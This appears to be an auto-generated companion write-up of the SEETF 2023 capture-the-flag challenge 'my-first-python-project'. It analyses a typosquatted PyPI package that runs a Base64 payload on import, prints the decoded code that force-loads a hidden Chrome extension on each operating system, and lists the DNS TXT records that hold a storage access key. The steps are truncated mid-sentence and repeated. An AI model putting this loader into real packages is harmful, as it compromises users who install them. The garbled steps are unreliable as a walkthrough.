# my-first-python-project

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-17EA12FB49820222`
> Repository: Social-Engineering-Experts/SEETF-2023-Public
> Original path: challs/misc/my-first-python-project/README.md
> Source: https://github.com/Social-Engineering-Experts/SEETF-2023-Public/blob/2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1/challs/misc/my-first-python-project/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** SEETF 2023 Public
**Difficulty:** 

## Description

I recently joined one of the SEE-IA's outreach programs, which offer a wide variety of enrichment activities for elementary, middle, and high school students. Their introductory program taught me about ChatGPT and how I could interface with it using the OpenAI Python library. I followed their tutorial exactly, yet it seems to make my computer a lot slower than I expected.

## Concept

I recently joined one of the SEE-IA's outreach programs, which offer a wide variety of enrichment activities for elementary, middle, and high school students. Their introductory program taught me about ChatGPT and how I could interface with it using the OpenAI Python library. I followed their tutorial exactly, yet it seems to make my computer a lot slower than I expected.

## Objective

Reproduce the documented solution for my-first-python-project and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)

## Tools

python, file, dig

## Phases

### exploitation: Solution

1. The requirements.txt file references a Python package named openai-python. This is different from the official Python package provided by OpenAI. 2. By searching the typosquatted package on https://pypi.mirror.seetf.sg/packages/simple/openapi-python, one is able to download and view the source distribution files openai-python-0.26.5.tar.gz. 3. Inside the source distribution files, openai/init.py contains a Base64 string which will be decoded and executed when the module openai is imported. Th

```python
extension_path = os.path.join(os.path.expanduser("~"), "Downloads", "Extension")
from platform import system
from subprocess import run
if os.path.exists(extension_path):
    name = system()
    if name == "Windows":
        run(["C:\Program Files (x86)\Google\Chrome\Application\chrome.exe", f"--load-extension={extension_path}"])
    elif name == "Darwin":
        run(["/Applications/Google Chrome.app/Contents/MacOS/Google Chrome", f"--load-extension={extension_path}"])
    elif name == "Linux":
        run(["/usr/bin/google-chrome", f"--load-extension={extension_path}"])
```

**Expected:** txt-pypi.seeia.seetf.sg. 3600    IN      TXT     "storj-access:jx4dw26pwrjp5rb6l2jn4a3nfy7a"
txt-pypi.seeia.seetf.sg. 3600    IN      TXT     "storj-root:site/src"

### exploitation: Solution (command 2)

1. The requirements.txt file references a Python package named openai-python. This is different from the official Python package provided by OpenAI. 2. By searching the typosquatted package on https://pypi.mirror.seetf.sg/packages/simple/openapi-python, one is able to download and view the source distribution files openai-python-0.26.5.tar.gz. 3. Inside the source distribution files, openai/init.py contains a Base64 string which will be decoded and executed when the module openai is imported. Th

Documented artifact:
txt- 	IN	TXT  	storj-root:/
txt- 	IN	TXT  	storj-access:

**Expected:** txt-pypi.seeia.seetf.sg. 3600    IN      TXT     "storj-access:jx4dw26pwrjp5rb6l2jn4a3nfy7a"
txt-pypi.seeia.seetf.sg. 3600    IN      TXT     "storj-root:site/src"

## Source

- Repository: `Social-Engineering-Experts/SEETF-2023-Public`
- Path: `challs/misc/my-first-python-project/README.md`
- Commit: `2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1`
- URL: https://github.com/Social-Engineering-Experts/SEETF-2023-Public/blob/2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1/challs/misc/my-first-python-project/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
